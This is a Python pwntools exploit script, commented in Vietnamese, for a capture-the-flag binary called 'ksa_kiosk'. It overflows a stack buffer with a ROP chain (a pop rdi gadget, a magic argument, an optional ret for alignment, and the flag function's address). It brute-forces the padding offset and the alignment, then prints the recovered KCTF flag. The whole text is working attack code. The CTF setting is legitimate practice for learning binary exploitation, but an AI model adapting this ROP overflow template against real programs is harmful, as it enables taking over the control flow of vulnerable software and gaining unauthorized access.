from pwn import *

# Cấu hình
exe = './ksa_kiosk'
elf = ELF(exe)

# --- THÔNG SỐ CHUẨN (Đã verify) ---
FLAG_FUNC_ADDR = 0x4013ac
POP_RDI        = 0x40150b
RET_GADGET     = 0x401377  # Gadget an toàn để align stack
MAGIC_VALUE    = 0x1337c0decafebeef

# Tắt log nhiễu để nhìn kết quả cho gọn
context.log_level = 'error'

def try_exploit(offset, use_ret_gadget):
    try:
        p = process(exe)
        
        # Tạo Payload
        payload = b'A' * offset
        payload += p64(POP_RDI)
        payload += p64(MAGIC_VALUE)
        
        if use_ret_gadget:
            payload += p64(RET_GADGET) # Thêm ret để căn chỉnh 16-byte
            
        payload += p64(FLAG_FUNC_ADDR)

        # Gửi payload
        p.sendlineafter(b'> ', b'1')
        p.sendlineafter(b'> ', b'Hacker')
        p.sendafter(b'> ', payload)
        
        # Đọc dữ liệu trả về
        result = p.recvall(timeout=1).decode(errors='ignore')
        p.close()
        
        # Kiểm tra xem có Flag không (Format: KCTF{...})
        if "KCTF{" in result or "Badge issued" in result:
            return result
            
    except Exception:
        pass
    return None

print("==========================================")
print("[-] BẮT ĐẦU VÉT CẠN OFFSET VÀ ALIGNMENT")
print("==========================================")

# Thử các offset từ 104 đến 160 (bước nhảy 8 byte)
found = False
for off in range(104, 161, 8):
    # Thử 2 trường hợp: Có thêm Ret và Không thêm Ret
    for align in [False, True]:
        status = "Có Ret" if align else "Không Ret"
        print(f"[*] Đang thử Offset: {off} | Align: {status} ... ", end="")
        
        flag = try_exploit(off, align)
        
        if flag:
            print("THÀNH CÔNG! (SUCCESS)")
            print("\n" + "="*40)
            print(f"PHÁT HIỆN CẤU HÌNH ĐÚNG:")
            print(f" -> Offset: {off}")
            print(f" -> Alignment (Ret Gadget): {status}")
            print("="*40)
            print("\n[+] NỘI DUNG FLAG TÌM ĐƯỢC:\n")
            print(flag)
            found = True
            break
        else:
            print("Thất bại.")
            
    if found: break

if not found:
    print("\n[-] Vẫn chưa tìm thấy Flag. Hãy kiểm tra lại file flag.txt và quyền truy cập.")